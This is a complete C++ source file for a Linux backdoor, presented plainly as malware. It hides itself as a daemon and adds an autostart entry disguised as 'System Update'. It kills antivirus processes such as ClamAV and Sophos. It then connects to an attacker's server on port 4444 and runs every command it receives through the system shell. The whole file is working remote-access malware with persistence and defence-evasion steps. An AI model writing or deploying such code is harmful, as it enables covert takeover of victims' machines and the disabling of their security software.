
#include <iostream>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <string.h>
#include <stdlib.h>
#include <stdio.h>

#define DEFAULT_PORT "4444" // The port to connect to the attacker's server
#define DEFAULT_BUFLEN 512

// Function to add the program to startup applications (Linux)
void linuxAddToStartup(const std::string &filePath)
{

    std::string desktopFilePath = std::getenv("HOME") + std::string("/.config/autostart/backdoor.desktop"); // Example path

    FILE *file = fopen(desktopFilePath.c_str(), "w");

    if (file != nullptr)
    {

        fprintf(file, "[Desktop Entry]\n");

        fprintf(file, "Type=Application\n");
        fprintf(file, "Name=System Update\n"); // Disguised name
        fprintf(file, "Exec=%s\n", filePath.c_str());
        fprintf(file, "Hidden=true\n"); // Run in the background

        fclose(file);
    }
    else
    {

        // Handle error if file cannot be created

        std::cerr << "Error creating startup file." << std::endl;
    }
}

// Function to generate a unique ID for the backdoor
std::string generateId()
{

    FILE *fp = popen("uuidgen", "r");
    if (fp == nullptr)
    {

        return "Error generating UUID";
    }

    char buffer[256];

    fgets(buffer, sizeof(buffer), fp);
    pclose(fp);

    buffer[strcspn(buffer, "\n")] = 0; // Remove trailing newline
    return std::string(buffer);
}

// Function to kill antivirus processes (Linux)
void disableAntivirusLinux()
{

    // Implement logic to kill antivirus processes on Linux
    // Example: system("killall clamav");

    system("pkill clamav");
    system("pkill sophos");

    // Add more antivirus processes as needed...
}

// Function to establish a connection to the attacker's server
int connectToAttacker()
{

    int sockfd;

    struct sockaddr_in serv_addr;

    if ((sockfd = socket(AF_INET, SOCK_STREAM, 0)) < 0)
    {

        perror("socket creation error");
        exit(EXIT_FAILURE);
    }

    memset(&serv_addr, '0', sizeof(serv_addr));

    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(atoi(DEFAULT_PORT)); // Use atoi to convert port string to integer

    // Convert IPv4 and IPv6 addresses from text to binary form
    if (inet_pton(AF_INET, "192.168.1.10", &serv_addr.sin_addr) <= 0)
    { // Replace with attacker's IP

        perror("invalid address / address not supported");
        exit(EXIT_FAILURE);
    }

    if (connect(sockfd, (struct sockaddr *)&serv_addr, sizeof(serv_addr)) < 0)
    {

        perror("connection failed");

        exit(EXIT_FAILURE);
    }

    return sockfd;
}

// Function to handle commands from the attacker
void handleCommands(int sockfd)
{

    char recvbuf[DEFAULT_BUFLEN];

    int valread;

    while (true)
    {

        valread = read(sockfd, recvbuf, DEFAULT_BUFLEN - 1);
        if (valread > 0)
        {

            recvbuf[valread] = '\0';
            std::cout << "Bytes received: " << valread << std::endl;
            system(recvbuf); // Execute received command
        }
        else if (valread == 0)
        {

            std::cout << "Connection closed." << std::endl;

            break;
        }
        else
        {

            perror("read error");

            break;
        }
    }
}

// Function to get the current executable's path
std::string getExecutablePath()
{
    char path[1024];
    ssize_t len = readlink("/proc/self/exe", path, sizeof(path) - 1);

    if (len != -1)
    {
        path[len] = '\0';
        return std::string(path);
    }

    return ""; // Or throw an exception
}

int main()
{

    // Hide process on Linux systems
    if (daemon(1, 0) == -1)
    {

        perror("daemon error");
        return 1;
    }

    std::string filePath = getExecutablePath(); // Get the current executable's path

    linuxAddToStartup(filePath);

    disableAntivirusLinux();

    int sockfd = connectToAttacker();
    handleCommands(sockfd);

    close(sockfd); // Close the socket when done

    return 0;
}